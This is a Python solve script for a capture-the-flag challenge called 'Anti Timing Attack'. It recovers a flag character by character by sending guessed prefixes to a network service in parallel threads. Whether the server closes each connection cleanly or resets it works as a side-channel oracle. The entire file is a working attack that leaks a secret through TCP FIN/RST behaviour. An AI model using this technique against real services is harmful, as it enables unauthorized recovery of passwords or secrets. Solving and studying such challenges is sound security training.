#!/usr/bin/env python3
"""Recover the flag from Anti Timing Attack via TCP FIN/RST behavior."""

from __future__ import annotations

import argparse
import socket
from concurrent.futures import ThreadPoolExecutor, as_completed


DEFAULT_ALPHABET = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}-!@#$%^&*()[]" + bytes(
    c for c in range(0x20, 0x7F) if c not in b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}-!@#$%^&*()[]"
)


def probe(host: str, port: int, payload: bytes, timeout: float) -> tuple[str, bytes]:
    """Return graceful/reset/timeout and any response bytes."""
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)
        prompt = sock.recv(6)
        if prompt != b"FLAG: ":
            raise RuntimeError(f"unexpected prompt: {prompt!r}")
        sock.sendall(payload + b"\n")
        response = bytearray()
        try:
            while True:
                chunk = sock.recv(4096)
                if not chunk:
                    return "graceful", bytes(response)
                response.extend(chunk)
        except ConnectionResetError:
            return "reset", bytes(response)
        except socket.timeout:
            return "timeout", bytes(response)


def recover(host: str, port: int, alphabet: bytes, timeout: float, initial: bytes) -> bytes:
    prefix = initial
    while True:
        found = None
        for offset in range(0, len(alphabet), 12):
            batch = alphabet[offset : offset + 12]
            with ThreadPoolExecutor(max_workers=len(batch)) as pool:
                futures = {pool.submit(probe, host, port, prefix + bytes([c]), timeout): c for c in batch}
                results = [(futures[f], *f.result()) for f in as_completed(futures)]
            exact = [c for c, _, response in results if b"correct!" in response]
            if exact:
                return prefix + bytes([exact[0]])
            graceful = [c for c, state, _ in results if state == "graceful"]
            if graceful:
                if len(graceful) != 1:
                    raise RuntimeError(f"ambiguous graceful candidates: {graceful!r}")
                found = graceful[0]
                break
        if found is None:
            raise RuntimeError("no candidate produced a graceful close")
        prefix += bytes([found])
        print(prefix.decode("ascii", errors="replace"), flush=True)


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("host")
    parser.add_argument("port", type=int)
    parser.add_argument("--timeout", type=float, default=3.0)
    parser.add_argument("--prefix", default="Alpaca{")
    args = parser.parse_args()
    flag = recover(args.host, args.port, DEFAULT_ALPHABET, args.timeout, args.prefix.encode())
    print(flag.decode("ascii"))


if __name__ == "__main__":
    main()
